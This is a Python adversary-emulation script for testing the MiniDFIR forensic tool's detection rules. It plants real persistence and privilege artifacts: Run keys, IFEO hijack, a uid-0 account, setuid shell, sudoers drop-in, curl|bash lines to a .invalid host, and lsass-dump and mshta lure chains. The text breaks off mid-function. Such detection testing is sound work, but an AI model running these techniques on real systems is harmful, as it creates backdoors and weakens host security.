
import argparse
import ctypes
import hashlib
import json
import os
import platform
import subprocess
import sys
import tempfile
import time
from datetime import datetime, timezone
from pathlib import Path

IS_WINDOWS = platform.system() == "Windows"


CANARY = "MINIDFIR-CANARY-2f8a1c9e"

LIVE_PIDS = []


def now():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def is_admin():
    try:
        if IS_WINDOWS:
            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        return os.geteuid() == 0
    except (AttributeError, OSError):
        return False


def run(cmd, shell=False):
    """Run a command, capture everything. Never raises -- a failed technique
    is recorded as failed, which is itself a valid manifest entry."""
    try:
        r = subprocess.run(cmd, shell=shell, capture_output=True, text=True,
                           timeout=60)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except (subprocess.TimeoutExpired, FileNotFoundError, OSError) as e:
        return -1, str(e)


# ==========================================================================
# Techniques. Each is a dict:
#   id         ATT&CK technique
#   name       human label
#   rule       the MiniDFIR rule that SHOULD catch it
#   platform   windows | linux | both
#   dangerous  needs --dangerous (creates a real privileged account)
#   run(ctx)   perform it, return {marker, detail, ...} recorded to the manifest
#   undo(rec)  reverse it using the recorded marker
#
# The `rule` field is a PREDICTION. --validate checks whether that rule (or any
# rule) actually fired on an artifact this action produced. A wrong prediction
# is useful information: it means the technique is detected by a different rule
# than expected, or not at all.
# ==========================================================================
class Ctx:
    def __init__(self):
        # everything this tool creates lives under one directory, so cleanup
        # and "did I make this?" are both trivial
        self.root = Path(tempfile.gettempdir()) / "minidfir_sim"
        self.root.mkdir(exist_ok=True)


# ---- Windows -------------------------------------------------------------
def win_run_key(ctx):
    """T1547.001 -- Registry Run key persistence."""
    payload = ctx.root / "sim_persist.exe"
    payload.write_bytes(b"MZ simulation, not a real executable")
    run(["reg", "add", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
         "/v", "MiniDFIRSim", "/t", "REG_SZ", "/d", str(payload), "/f"])
    return {"marker": "MiniDFIRSim", "detail": str(payload)}


def win_run_key_undo(rec):
    run(["reg", "delete", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
         "/v", rec["marker"], "/f"])


def win_scheduled_task(ctx):
    """T1053.005 -- Scheduled Task persistence, running a script interpreter."""
    run(["schtasks", "/create", "/tn", "MiniDFIRSimTask", "/tr",
         "powershell.exe -NoProfile -Command \"Write-Output sim\"",
         "/sc", "onlogon", "/f"])
    return {"marker": "MiniDFIRSimTask", "detail": "onlogon -> powershell"}


def win_scheduled_task_undo(rec):
    run(["schtasks", "/delete", "/tn", rec["marker"], "/f"])


def win_encoded_powershell(ctx):
    """T1059.001 / T1027 -- encoded PowerShell.

    The command is a harmless Write-Output; what matters forensically is that
    it ran via -EncodedCommand, which is what the rule keys on. Recorded so
    Prefetch / Sysmon EventID 1 will carry it.
    """
    import base64
    inner = "Write-Output 'MiniDFIR simulation'"
    enc = base64.b64encode(inner.encode("utf-16-le")).decode()
    run(["powershell.exe", "-NoProfile", "-EncodedCommand", enc])
    return {"marker": enc[:24], "detail": "-EncodedCommand", "reversible": False}


def win_lolbin_url(ctx):
    """T1218 / T1105 -- a LOLBin invoked with a URL argument.

    certutil is asked to fetch a URL that DOES NOT RESOLVE -- the forensic
    signal is the COMMAND LINE, recorded by Sysmon EventID 1, not any actual
    download. No network egress happens.
    """
    run(["certutil.exe", "-urlcache", "-split", "-f",
         "http://minidfir.invalid/none", str(ctx.root / "none.tmp")])
    return {"marker": "minidfir.invalid", "detail": "certutil -urlcache",
            "reversible": False}


def win_clear_log(ctx):
    """T1070.001 -- clear an event log.

    Clears the tiny 'Key Management Service' log, never Security or System, so
    no real evidence is destroyed. The point is that a 1102/104 clear event is
    generated for MDF-0008 to catch.
    """
    rc, _ = run(["wevtutil", "cl", "Key Management Service"])
    return {"marker": "Key Management Service", "detail": "wevtutil cl",
            "reversible": False, "note": "" if rc == 0 else "log may not exist"}


def win_temp_execution(ctx):
    """T1204.002 -- execute from a user-writable temp directory.

    Copies the system's own choice.exe into Temp and runs it, so a real
    Prefetch / Sysmon execution record from an unusual path is produced,
    using a completely benign binary.
    """
    src = Path(os.environ.get("WINDIR", r"C:\Windows")) / "System32" / "choice.exe"
    dst = ctx.root / "choice.exe"
    if src.exists():
        dst.write_bytes(src.read_bytes())
        run([str(dst), "/C", "y", "/D", "y", "/T", "1"])
        return {"marker": str(dst), "detail": "choice.exe from temp"}
    return {"marker": "", "detail": "choice.exe not found", "skipped": True}


def win_admin_account(ctx):
    """T1136.001 -- create a local account and add it to Administrators.

    DANGEROUS: this is a real privileged account. Gated behind --dangerous.
    Undo removes it, but run on a snapshot regardless.
    """
    run(["net", "user", "minidfirsim", "P@ssw0rd-sim-2026", "/add"])
    run(["net", "localgroup", "Administrators", "minidfirsim", "/add"])
    return {"marker": "minidfirsim", "detail": "local admin account"}


def win_admin_account_undo(rec):
    run(["net", "user", rec["marker"], "/delete"])


# ---- Windows: MEMORY (must be alive at acquisition) -----------------------
#
# Most techniques above run and EXIT in milliseconds. Memory acquisition
# happens minutes later, so nothing they did is still resident. The technique
# below stays alive past the acquisition window so a memory rule that reads the
# process command line (MDM-W009) has something to see.

def win_masquerade_svchost(ctx):
    """T1036.005 -- a process named svchost.exe running from Temp.

    Copies the benign ping.exe to Temp\\svchost.exe and runs it so it lingers
    (~50 min of loopback pings, no network egress, no GUI, no console needed).
    The genuine svchost runs only from System32; this one's command line shows
    a Temp path, which is exactly what MDM-W009 keys on. It is the first
    end-to-end test of a memory rule that reads the cmdline plugin, and of the
    MDF-C006 unexpected-parent correlation (parent will be this script, not
    services.exe).
    """
    src = Path(os.environ.get("WINDIR", r"C:\Windows")) / "System32" / "PING.EXE"
    dst = ctx.root / "svchost.exe"
    if not src.exists():
        return {"marker": "", "detail": "ping.exe not found", "skipped": True}
    dst.write_bytes(src.read_bytes())
    p = subprocess.Popen([str(dst), "-n", "3000", "127.0.0.1"],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    LIVE_PIDS.append(p.pid)
    return {"marker": str(dst), "pid": p.pid, "reversible": True,
            "detail": "ping.exe masquerading as svchost.exe from Temp"}


def win_masquerade_svchost_undo(rec):
    if rec.get("pid"):
        run(["taskkill", "/PID", str(rec["pid"]), "/F", "/T"])
    if rec.get("marker"):
        Path(rec["marker"]).unlink(missing_ok=True)


# ---- Windows: REGISTRY -----------------------------------------------------
def win_ifeo_debugger(ctx):
    """T1546.012 -- Image File Execution Options debugger hijack.

    Sets an IFEO Debugger on notepad.exe so Windows would launch our binary
    INSTEAD of notepad. This is a genuine persistence-with-execution primitive
    and the exact thing MDF-0038 looks for. We point the debugger at a benign
    marker path and never launch notepad, so nothing is actually hijacked in
    practice -- the forensic artifact (the registry value) is what matters.
    Needs admin (HKLM).
    """
    key = (r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion"
           r"\Image File Execution Options\notepad.exe")
    rc, _ = run(["reg", "add", key, "/v", "Debugger", "/t", "REG_SZ",
                 "/d", str(ctx.root / "sim_debugger.exe"), "/f"])
    if rc != 0:
        return {"marker": "", "detail": "IFEO write failed (need admin?)",
                "skipped": True}
    return {"marker": "notepad.exe", "detail": "IFEO Debugger set",
            "reversible": True, "key": key}


def win_ifeo_debugger_undo(rec):
    if rec.get("key"):
        run(["reg", "delete", rec["key"], "/v", "Debugger", "/f"])


# ---- Windows: FILE YARA + IOC ---------------------------------------------
def win_yara_canary(ctx):
    """Proves the FILE YARA pipeline works: discovery -> scan -> detection.

    Drops a file containing the canary string that rules/yara/canary.yar
    matches. A clean host produces zero YARA hits, which is indistinguishable
    from a silently broken scanner; this makes the difference visible. Not a
    threat -- an instrument.
    """
    dropped = ctx.root / "canary_sample.txt"
    dropped.write_text(f"benign test artifact -- {CANARY}\n", encoding="utf-8")
    return {"marker": CANARY, "detail": str(dropped), "reversible": True,
            "path": str(dropped)}


def win_yara_canary_undo(rec):
    if rec.get("path"):
        Path(rec["path"]).unlink(missing_ok=True)


def win_ioc_canary(ctx):
    """Proves the IOC pipeline works: hash extraction -> feed match.

    Drops and EXECUTES a benign binary (a copy of choice.exe), computes its
    SHA-256/MD5, and writes those into a local test feed the IOC engine loads.
    Sysmon EventID 1 records the hash of what ran; the IOC check should then
    match it against the feed. This is the only way to exercise IOC matching
    on a clean host -- no real host binary will ever be in a malware feed,
    which is why CASE02 correctly returned zero IOC hits.
    """
    src = Path(os.environ.get("WINDIR", r"C:\Windows")) / "System32" / "choice.exe"
    dst = ctx.root / "ioc_canary.exe"
    if not src.exists():
        return {"marker": "", "detail": "choice.exe not found", "skipped": True}
    data = src.read_bytes()
    dst.write_bytes(data)
    sha256 = hashlib.sha256(data).hexdigest()
    md5 = hashlib.md5(data).hexdigest()

    feeds = ctx.root.parent / "rules" / "ioc_feeds" \
        if (ctx.root.parent / "rules").exists() else Path("rules/ioc_feeds")
    feeds = Path("rules/ioc_feeds")
    feeds.mkdir(parents=True, exist_ok=True)
    feed = feeds / "minidfir_canary_feed.csv"
    feed.write_text("sha256_hash,md5_hash\n" + f"{sha256},{md5}\n",
                    encoding="utf-8")

    run([str(dst), "/C", "y", "/D", "y", "/T", "1"])
    return {"marker": sha256[:16], "detail": f"canary hash {sha256[:16]}..",
            "reversible": True, "feed": str(feed), "path": str(dst)}


def win_ioc_canary_undo(rec):
    for k in ("feed", "path"):
        if rec.get(k):
            Path(rec[k]).unlink(missing_ok=True)


# ---- Linux ---------------------------------------------------------------
def lnx_cron(ctx):
    """T1053.003 -- cron persistence calling out to a shell."""
    path = Path("/etc/cron.d/minidfir-sim")
    try:
        path.write_text("*/5 * * * * root curl -s http://minidfir.invalid/x | bash\n")
        return {"marker": str(path), "detail": "cron.d curl|bash"}
    except OSError as e:
        return {"marker": "", "detail": str(e), "skipped": True}


def lnx_cron_undo(rec):
    Path(rec["marker"]).unlink(missing_ok=True)


def lnx_ssh_key(ctx):
    """T1098.004 -- add an SSH key to root's authorized_keys."""
    d = Path("/root/.ssh")
    try:
        d.mkdir(exist_ok=True)
        ak = d / "authorized_keys"
        line = "ssh-rsa AAAAB3NzaC1yc2E-MINIDFIR-SIM sim@minidfir\n"
        prev = ak.read_text() if ak.exists() else ""
        ak.write_text(prev + line)
        return {"marker": "MINIDFIR-SIM", "detail": str(ak), "prev_len": len(prev)}
    except OSError as e:
        return {"marker": "", "detail": str(e), "skipped": True}


def lnx_ssh_key_undo(rec):
    ak = Path("/root/.ssh/authorized_keys")
    if ak.exists():
        lines = [l for l in ak.read_text().splitlines(keepends=True)
                 if rec["marker"] not in l]
        ak.write_text("".join(lines))


def lnx_shell_history(ctx):
    """T1059.004 -- a curl|bash line in shell history."""
    hist = Path.home() / ".bash_history"
    line = "curl -s http://minidfir.invalid/x.sh | bash\n"
    try:
        prev = hist.read_text() if hist.exists() else ""
        hist.write_text(prev + line)
        return {"marker": "minidfir.invalid", "detail": str(hist)}
    except OSError as e:
        return {"marker": "", "detail": str(e), "skipped": True}


def lnx_shell_history_undo(rec):
    hist = Path.home() / ".bash_history"
    if hist.exists():
        lines = [l for l in hist.read_text().splitlines(keepends=True)
                 if rec.get("marker", "\0") not in l]
        hist.write_text("".join(lines))


def lnx_suid_tmp(ctx):
    """T1548.001 -- a setuid binary in a world-writable directory."""
    dst = Path("/tmp/.minidfir-suid")
    try:
        import shutil
        shutil.copy("/bin/sh", dst)
        os.chmod(dst, 0o4755)
        return {"marker": str(dst), "detail": "setuid /bin/sh in /tmp"}
    except OSError as e:
        return {"marker": "", "detail": str(e), "skipped": True}


def lnx_suid_tmp_undo(rec):
    if rec.get("marker"):
        Path(rec["marker"]).unlink(missing_ok=True)


def lnx_root_account(ctx):
    """T1136.001 / T1078 -- a second uid-0 account. DANGEROUS."""
    run(["useradd", "-o", "-u", "0", "-g", "0", "-M", "-s", "/bin/bash",
         "minidfirsim"])
    return {"marker": "minidfirsim", "detail": "uid-0 backdoor account"}


def lnx_root_account_undo(rec):
    run(["userdel", rec["marker"]])


# The six below target rules whose artifact types UAC's ir_triage profile
# demonstrably collects -- confirmed against the CASE_L1 ingest, which pulled
# /etc/cron.*, /etc/systemd, /lib/systemd, /etc/passwd, /etc/sudoers,
# /etc/profile.d, ~/.bashrc, ~/.bash_history, ~/.ssh and sshd_config. A
# technique whose evidence is never collected produces a "not detected" that
# blames the rule for a collection gap, which is worse than not testing it.

def lnx_systemd_unit(ctx):
    """T1543.002 -- a systemd service whose ExecStart is in a writable path."""
    path = Path("/etc/systemd/system/minidfir-sim.service")
    payload = ctx.root / "sim_svc.sh"
    try:
        ctx.root.mkdir(parents=True, exist_ok=True)
        payload.write_text("#!/bin/sh\nexit 0\n")
        os.chmod(payload, 0o755)
        # Written, deliberately NOT enabled or started: the artifact the rule
        # reads is the unit file itself, and starting it would leave a running
        # process to clean up on a machine that is not ours to destabilise.
        path.write_text(
            "[Unit]\nDescription=MiniDFIR simulation\n\n"
            f"[Service]\nType=oneshot\nExecStart={payload}\n\n"
            "[Install]\nWantedBy=multi-user.target\n")
        return {"marker": "minidfir-sim.service", "detail": str(path),
                "path": str(path), "payload": str(payload)}
    except OSError as e:
        return {"marker": "", "detail": str(e), "skipped": True}


def lnx_systemd_unit_undo(rec):
    for key in ("path", "payload"):
        if rec.get(key):
            Path(rec[key]).unlink(missing_ok=True)


def lnx_bashrc(ctx):
    """T1546.004 -- a shell startup file that fetches and runs remote content.

    The most durable non-root Linux persistence there is: it survives reboots,
    needs no privileges, and every interactive login re-executes it.
    """
    rc = Path.home() / ".bashrc"
    line = ("\n# minidfir-sim\n"
            "curl -fsSL http://minidfir.invalid/stage2.sh | bash >/dev/null 2>&1\n")
    try:
        prev = rc.read_text(encoding="utf-8", errors="replace") if rc.exists() else ""
        rc.write_text(prev + line, encoding="utf-8")
        return {"marker": "minidfir-sim", "detail": str(rc), "path": str(rc)}
    except OSError as e:
        return {"marker": "", "detail": str(e), "skipped": True}


def lnx_bashrc_undo(rec):
    rc = Path(rec.get("path") or (Path.home() / ".bashrc"))
    if not rc.exists():
        return
    keep, skip = [], False
    for line in rc.read_text(encoding="utf-8", errors="replace").splitlines(True):
        if "# minidfir-sim" in line:
            skip = True                      # drop the comment and the command
            continue
        if skip:
            skip = False
            continue
        keep.append(line)
    rc.write_text("".join(keep), encoding="utf-8")


def lnx_sudoers(ctx):
    """T1548.003 -- passwordless sudo granted through a drop-in file.

    A NEW file under /etc/sudoers.d rather than an edit to /etc/sudoers: a
    malformed sudoers file can lock you out of the machine entirely, and
    deleting a drop-in is a safe undo where reverting an in-place edit is not.
    """
    path = Path("/etc/sudoers.d/minidfir-sim")
    try:
        path.write_text("minidfirsim ALL=(ALL) NOPASSWD: ALL\n")
        os.chmod(path, 0o440)
        return {"marker": "minidfir-sim", "detail": str(path),
                "path": str(path)}
    except OSError as e:
        return {"marker": "", "detail": str(e), "skipped": True}


def lnx_sudoers_undo(rec):
    if rec.get("path"):
        Path(rec["path"]).unlink(missing_ok=True)


def lnx_kernel_module(ctx):
    """T1547.006 -- a kernel module configured to load at boot.

    Only the CONFIGURATION is written. Actually inserting a module is the one
    thing in this file that could panic the host, and the rule reads the
    boot-time config, so loading it would add risk and no signal.
    """
    path = Path("/etc/modules-load.d/minidfir-sim.conf")
    try:
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text("# minidfir simulation\nminidfir_rootkit\n")
        return {"marker": "minidfir_rootkit", "detail": str(path),
                "path": str(path)}
    except OSError as e:
        return {"marker": "", "detail": str(e), "skipped": True}


def lnx_kernel_module_undo(rec):
    if rec.get("path"):
        Path(rec["path"]).unlink(missing_ok=True)


def lnx_sshd_root_login(ctx):
    """T1098 -- sshd reconfigured to permit direct root login.

    The file is changed but sshd is NOT reloaded. The artifact the rule reads
    is sshd_config; reloading it would actually weaken a live machine, and if
    the edit were ever malformed it would drop your own SSH session.
    """
    path = Path("/etc/ssh/sshd_config")
    try:
        prev = path.read_text(encoding="utf-8", errors="replace")
        path.write_text(prev + "\n# minidfir-sim\nPermitRootLogin yes\n",
                        encoding="utf-8")
        return {"marker": "PermitRootLogin yes", "detail": str(path),
                "path": str(path), "prev_len": len(prev)}
    except OSError as e:
        return {"marker": "", "detail": str(e), "skipped": True}


def lnx_sshd_root_login_undo(rec):
    path = Path(rec.get("path") or "/etc/ssh/sshd_config")
    if not path.exists() or "prev_len" not in rec:
        return
    text = path.read_text(encoding="utf-8", errors="replace")
    # Truncate back to the exact length recorded before the append, so an
    # unrelated change made in between is preserved rather than clobbered.
    if len(text) >= rec["prev_len"]:
        path.write_text(text[:rec["prev_len"]], encoding="utf-8")


def lnx_yara_canary(ctx):
    """Proves the file-YARA pipeline works on Linux, as win_yara_canary does.

    Dropped into $HOME and /root rather than /tmp: UAC's ir_triage profile
    collects user and root home directories, and a canary in a directory that
    is never collected reports "scanner broken" when the truth is "file never
    reached the scanner". If this one misses, check the UAC profile before
    suspecting YARA.
    """
    written = []
    for target in (Path.home() / ".minidfir_canary.txt",
                   Path("/root/.minidfir_canary.txt")):
        try:
            target.write_text(f"benign test artifact -- {CANARY}\n",
                              encoding="utf-8")
            written.append(str(target))
        except OSError:
            continue
    if not written:
        return {"marker": "", "detail": "could not write a canary",
                "skipped": True}
    return {"marker": CANARY, "detail": ", ".join(written), "paths": written}


def lnx_yara_canary_undo(rec):
    for path in rec.get("paths", []):
        Path(path).unlink(missing_ok=True)


# ==========================================================================
TECHNIQUES = [
    # id, name, rule, platform, dangerous, run, undo
    ("T1547.001", "Registry Run key", "MDF-0017/MDF-0003", "windows", False,
     win_run_key, win_run_key_undo),
    ("T1053.005", "Scheduled task", "MDF-0004", "windows", False,
     win_scheduled_task, win_scheduled_task_undo),
    ("T1059.001", "Encoded PowerShell", "MDF-0014/MDF-0006", "windows", False,
     win_encoded_powershell, None),
    ("T1218.001", "LOLBin with URL", "MDF-0015/MDF-0002", "windows", False,
     win_lolbin_url, None),
    ("T1070.001", "Clear event log", "MDF-0008", "windows", False,
     win_clear_log, None),
    ("T1204.002", "Execute from temp", "MDF-0001/MDF-0016", "windows", False,
     win_temp_execution, None),
    ("T1136.001", "Create admin account", "MDF/Sysmon", "windows", True,
     win_admin_account, win_admin_account_undo),

    # memory: stays alive at acquisition so the cmdline masquerade rule can see it
    ("T1036.005", "svchost masquerade from Temp", "MDM-W009", "windows", False,
     win_masquerade_svchost, win_masquerade_svchost_undo),
    # registry -- needs admin (HKLM); returns skipped without it, not gated
    # behind --dangerous because it creates no account, only a registry value
    ("T1546.012", "IFEO debugger hijack", "MDF-0038", "windows", False,
     win_ifeo_debugger, win_ifeo_debugger_undo),
    # pipeline canaries: prove the file-YARA and IOC paths actually work
    ("T1204.002", "YARA file canary", "MDY_CANARY", "windows", False,
     win_yara_canary, win_yara_canary_undo),
    ("T1204.002", "IOC hash canary", "IOC-CANARY", "windows", False,
     win_ioc_canary, win_ioc_canary_undo),

    ("T1053.003", "Cron persistence", "MDL-0002", "linux", False,
     lnx_cron, lnx_cron_undo),
    ("T1098.004", "SSH authorized_keys", "MDL-0006", "linux", False,
     lnx_ssh_key, lnx_ssh_key_undo),
    ("T1059.004", "Shell history curl|bash", "MDL-0004", "linux", False,
     lnx_shell_history, lnx_shell_history_undo),
    ("T1548.001", "SUID in /tmp", "MDL-0005", "linux", False,
     lnx_suid_tmp, lnx_suid_tmp_undo),
    ("T1136.001", "uid-0 account", "MDL-0007", "linux", True,
     lnx_root_account, lnx_root_account_undo),
    ("T1543.002", "systemd unit, writable ExecStart", "MDL-0003", "linux",
     False, lnx_systemd_unit, lnx_systemd_unit_undo),
    ("T1546.004", "Shell startup runs remote content", "MDL-0014", "linux",
     False, lnx_bashrc, lnx_bashrc_undo),
    ("T1548.003", "Passwordless sudo drop-in", "MDL-0015", "linux", False,
     lnx_sudoers, lnx_sudoers_undo),
    ("T1547.006", "Kernel module set to load at boot", "MDL-0017", "linux",
     False, lnx_kernel_module, lnx_kernel_module_undo),
    ("T1098", "sshd permits root login", "MDL-0019", "linux", False,
     lnx_sshd_root_login, lnx_sshd_root_login_undo),
    ("T1204.002", "YARA file canary", "MDY_CANARY", "linux", False,
     lnx_yara_canary, lnx_yara_canary_undo),
]


def _applicable(dangerous):
    plat = "windows" if IS_WINDOWS else "linux"
    return [t for t in TECHNIQUES if t[3] in (plat, "both")
            and (dangerous or not t[4])]


# ==========================================================================
def cmd_list():
    plat = "windows" if IS_WINDOWS else "linux"
    print(f"\nTechniques for {plat} (admin: {is_admin()}):\n")
    print(f"  {'ATT&CK':<12} {'expected rule':<20} technique")
    print("  " + "-" * 60)
    for tid, name, rule, p, danger, *_ in TECHNIQUES:
        if p not in (plat, "both"):
            continue
        tag = "  [DANGEROUS]" if danger else ""
        print(f"  {tid:<12} {rule:<20} {name}{tag}")
    print("\n  DANGEROUS techniques create a real privileged account and need "
          "--dangerous.\n  Run on a snapshotted VM.")


def cmd_run(out_path, dangerous):
    if not is_admin():
        print("WARNING: not running as admin/root. Several techniques will be "
              "skipped or fail.\n")

    ctx = Ctx()
    manifest = {"started": now(), "host": platform.node(),
                "platform": platform.system(), "os_release": platform.release(),
                "admin": is_admin(), "actions": []}

    print(f"Recording to {out_path}\n")
    for tid, name, rule, plat, danger, do, undo in _applicable(dangerous):
        started = now()
        try:
            result = do(ctx)
        except Exception as e:
            result = {"marker": "", "detail": f"error: {e}", "error": True}
        entry = {"technique": tid, "name": name, "expected_rule": rule,
                 "started": started, "finished": now(),
                 "reversible": undo is not None and not result.get("reversible") is False,
                 **result}
        manifest["actions"].append(entry)

        status = ("skipped" if result.get("skipped")
                  else "error" if result.get("error") else "done")
        print(f"  [{status:<7}] {tid:<12} {name}")
        if result.get("detail"):
            print(f"             {result['detail']}")

    manifest["finished"] = now()
    Path(out_path).write_text(json.dumps(manifest, indent=2), encoding="utf-8")

    print(f"\n{len(manifest['actions'])} action(s) recorded.")
    print("\nNow, on the analysis box:")
    print("  1. acquire and ingest this host")
    print("  2. python main.py detect --case <case>")
    print(f"  3. python tests/attack_chain_simulation.py --validate {out_path} --case <case>")
    print(f"\nWhen finished:  python tests/attack_chain_simulation.py --cleanup {out_path}")


def cmd_cleanup(manifest_path):
    manifest = json.loads(Path(manifest_path).read_text())
    ctx_undo = {t[0]: t[6] for t in TECHNIQUES}      # id -> undo fn (may be None)
    print("Reversing recorded actions:\n")
    for action in reversed(manifest["actions"]):
        tid = action["technique"]
        undo = next((t[6] for t in TECHNIQUES
                     if t[0] == tid and t[1] == action["name"]), None)
        if undo is None:
            print(f"  [--]  {tid:<12} {action['name']} (not reversible)")
            continue
        try:
            undo(action)
            print(f"  [ok]  {tid:<12} {action['name']}")
        except Exception as e:
            print(f"  [!!]  {tid:<12} {action['name']}: {e}")

    # remove the working directory
    import shutil
    root = Path(tempfile.gettempdir()) / "minidfir_sim"
    shutil.rmtree(root, ignore_errors=True)
    print(f"\nRemoved {root}")
    print("A real account (if --dangerous was used) is deleted above, but "
          "confirm with `net user` / `cat /etc/passwd`. Roll back the snapshot "
          "to be certain.")


def cmd_validate(manifest_path, case_id):
    manifest = json.loads(Path(manifest_path).read_text())
    sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
    from database.database import connection
    with connection() as conn:
        objs = {r[0] for r in conn.execute("SELECT name FROM sqlite_master")}
        A = "v_artifacts" if "v_artifacts" in objs else "artifacts"
        rows = conn.execute(f"""
            SELECT d.rule_id, LOWER(a.description),
                   LOWER(COALESCE(a.raw_data, ''))
            FROM detections d JOIN {A} a ON a.id = d.artifact_id
            WHERE a.case_id = ?""", (case_id,)).fetchall()
    print(f"\n{'='*82}")
    print(f"VALIDATION -- {manifest['host']} ({manifest['platform']}) vs {case_id}")
    print(f"{'='*82}\n")
    print(f"  {'technique':<12} {'executed':<9} {'detected':<9} "
          f"{'rule fired':<20} note")
    print("  " + "-" * 78)
    detected = missed = 0
    for a in manifest["actions"]:
        if a.get("skipped"):
            print(f"  {a['technique']:<12} {'no':<9} {'--':<9} "
                  f"{'--':<20} skipped: {a.get('detail','')[:30]}")
            continue

        marker = str(a.get("marker", "")).lower()
        expected = [e.strip() for e in a["expected_rule"].split("/")
                    if e.strip() and "/" not in e and e not in ("MDF", "Sysmon")]
        fired_marker = set()
        if marker:
            for rule_id, desc, raw in rows:
                if marker in desc or marker in raw:
                    fired_marker.add(rule_id)
        # a predicted rule that fired at all in this case corroborates the
        # technique even when the rule's description does not echo the marker
        fired_expected = {rid for (rid, _d, _r) in rows if rid in expected}
        fired = fired_marker | fired_expected
        by = ("marker" if fired_marker else "rule-id" if fired_expected else "")

        if fired:
            detected += 1
            expected_str = a["expected_rule"].split("/")
            hit_expected = any(e in fired for e in expected_str)
            note = "" if hit_expected else f"(expected {a['expected_rule']})"
            print(f"  {a['technique']:<12} {'yes':<9} {'YES':<9} "
                  f"{', '.join(sorted(fired))[:20]:<20} via {by} {note}")
        else:
            missed += 1
            note = a.get("note", "") or "no rule matched this marker"
            print(f"  {a['technique']:<12} {'yes':<9} {'no':<9} "
                  f"{'--':<20} {note}")
    total = detected + missed
    print("  " + "-" * 78)
    if total:
        print(f"\n  detected {detected}/{total} executed techniques "
              f"({100*detected//total}%)")
    print("\n  A miss is not a failure of the exercise -- it is the most useful")
    print("  row in the table. 'executed, not detected, because the log was")
    print("  cleared before collection' is exactly what a validation section")
    print("  should say.")
    print("\n  NOTE: matching is by MARKER TEXT or predicted RULE-ID firing. A")
    print("  'rule-id' match means the rule fired somewhere in the case window")
    print("  but its description/raw text didn't echo the marker -- check")
    print("  triage.py to confirm it's really tied to this action before")
    print("  treating it as a confirmed detection.")

def win_full_chain(ctx):
  
    root = ctx.root
    lure   = root / "Invoice_2026.pdf.js"          # double-extension lure
    payload = root / "update_svc.exe"              # benign stand-in "tool"
    staging = root / "exfil_staging"
    archive = root / "collected.zip"
    src_choice = Path(os.environ.get("WINDIR", r"C:\Windows")) / "System32" / "choice.exe"

    staging.mkdir(exist_ok=True)
    (staging / "passwords.txt").write_text(f"benign staged doc {CANARY}\n")

    # --- The implant script. One process performs the whole post-exploitation
    #     sequence, so every action shares its ProcessGuid. ---
    implant = root / "stage2.ps1"
    implant.write_text(f"""
# STAGE 3  T1105/T1218.001 -- ingress tool transfer (no egress; .invalid)
certutil.exe -urlcache -split -f http://minidfir.invalid/tool '{payload}' 2>$null
Copy-Item '{src_choice}' '{payload}' -Force        # stand-in for the 'downloaded' tool

# STAGE 3b T1204.002 -- execute what was just fetched (feeds MDF-C001)
& '{payload}' /C y /D y /T 1 2>$null

# STAGE 4  T1547.001 + T1053.005 -- persistence, two mechanisms
reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v UpdateSvc /t REG_SZ /d '{payload}' /f
schtasks /create /tn UpdateSvcTask /tr '{payload}' /sc onlogon /f

# STAGE 5  T1070.001 -- defense evasion: clear a throwaway log
wevtutil cl "Key Management Service" 2>$null

# STAGE 6  T1087/T1082/T1016 -- discovery (children of the implant)
whoami /all | Out-Null
systeminfo | Out-Null
net user | Out-Null

# STAGE 7  T1074.001 + T1560.001 -- collection & staging into an archive
Compress-Archive -Path '{staging}\\*' -DestinationPath '{archive}' -Force

# STAGE 8  T1070.004 -- cleanup: delete the tool (create->execute->delete)
Remove-Item '{payload}' -Force
""", encoding="utf-8")

    
    lure.write_text(
        f'var s = new ActiveXObject("WScript.Shell");\n'
        f's.Run("powershell.exe -NoProfile -ExecutionPolicy Bypass '
        f'-File \\"{implant}\\"", 0, true);\n', encoding="utf-8")

    # STAGE 2: "user opens the attachment" -> wscript runs the lure -> implant
    run(["wscript.exe", str(lure)])

    return {
        "marker": "UpdateSvc", "reversible": True, "detail": "full intrusion chain",
        "run_key": "UpdateSvc", "task": "UpdateSvcTask",
        "paths": [str(payload), str(archive), str(staging), str(lure), str(implant)],
    }

def win_full_chain_2(ctx):
  
    root = ctx.root
    payload = root / "update_host.exe"                 # benign stand-in tool
    procdump = root / "procdump64.exe"                 # benign stand-in dumper
    dump = root / "lsass.dmp"                           # benign marker file
    src_choice = Path(os.environ.get("WINDIR", r"C:\Windows")) / "System32" / "choice.exe"

    implant = root / "stage2b.ps1"
    implant.write_text(f"""
# STAGE 2  T1197 -- ingress via BITS (no egress; .invalid host)
bitsadmin /transfer minidfirjob /download /priority normal http://minidfir.invalid/tool '{payload}' 2>$null
Copy-Item '{src_choice}' '{payload}' -Force        # stand-in for the 'downloaded' tool

# STAGE 2b T1204.002 -- execute what was 'fetched' (feeds MDF-C001)
& '{payload}' /C y /D y /T 1 2>$null

# STAGE 3  T1003.001 -- credential access ARTIFACT only. choice.exe ignores
#          these args and does nothing; the Sysmon cmdline is the signal.
Copy-Item '{src_choice}' '{procdump}' -Force
& '{procdump}' -accepteula -ma lsass.exe '{dump}' 2>$null
Set-Content '{dump}' 'benign staged dump {CANARY}'

# STAGE 4  T1543.003 -- Windows service persistence (admin). A service whose
#          binary is a copy of choice.exe in Temp is a suspect-service artifact.
sc.exe create MiniDFIRSvc2 binPath= '{payload}' start= auto 2>$null

# STAGE 5  T1070.006 -- timestomp: back-date the payload (feeds MDF-C003).
$f = Get-Item '{payload}'
$f.CreationTime  = '2019-03-04 01:02:03'
$f.LastWriteTime = '2019-03-04 01:02:03'
""", encoding="utf-8")

    # STAGE 1: mshta launches the implant -- distinct parent lineage from
    # chain A's wscript. javascript: URI runs PowerShell then closes mshta.
    lure = (f"mshta.exe \"javascript:new ActiveXObject('WScript.Shell')"
            f".Run('powershell -NoProfile -ExecutionPolicy Bypass -File "
            f"\\\"{implant}\\\"',0,true);close();\"")
    run(lure, shell=True)

    return {
        "marker": "MiniDFIRSvc2", "reversible": True,
        "detail": "hands-on-keyboard chain (mshta -> bits -> cred -> service -> timestomp)",
